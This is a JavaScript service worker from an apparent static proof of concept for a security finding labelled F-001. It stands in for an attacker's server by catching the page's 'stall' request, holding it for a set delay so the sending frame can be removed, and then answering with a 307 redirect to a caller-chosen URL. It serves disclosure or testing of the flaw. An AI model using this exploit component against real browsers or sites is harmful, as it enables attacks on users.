// F-001 static PoC: service worker.
//
// A real attacker would run a small web server. To keep this PoC a set of static files, the service worker
// stands in for that server: it catches the page's own request to "stall", holds it for a moment so the page
// can remove the frame that sent it, and then answers with a redirect (307) to the target given in "to".
//
//   stall?d=<milliseconds>&to=<absolute http(s) URL>

self.addEventListener('install', () => self.skipWaiting());
self.addEventListener('activate', (event) => event.waitUntil(self.clients.claim()));

self.addEventListener('fetch', (event) => {
  const url = new URL(event.request.url);
  if (!url.pathname.endsWith('/stall')) return;

  const rawDelay = parseInt(url.searchParams.get('d') || '1500', 10);
  const delay = Math.max(0, Math.min(60000, Number.isFinite(rawDelay) ? rawDelay : 1500));
  let target;
  try {
    target = new URL(url.searchParams.get('to') || '');
  } catch (e) {
    target = null;
  }
  if (!target || !/^https?:$/.test(target.protocol)) {
    event.respondWith(new Response('missing or invalid "to"', { status: 400 }));
    return;
  }

  event.respondWith(new Promise((resolve) => {
    setTimeout(() => resolve(new Response(null, {
      status: 307,
      headers: { 'Location': target.href }
    })), delay);
  }));
});
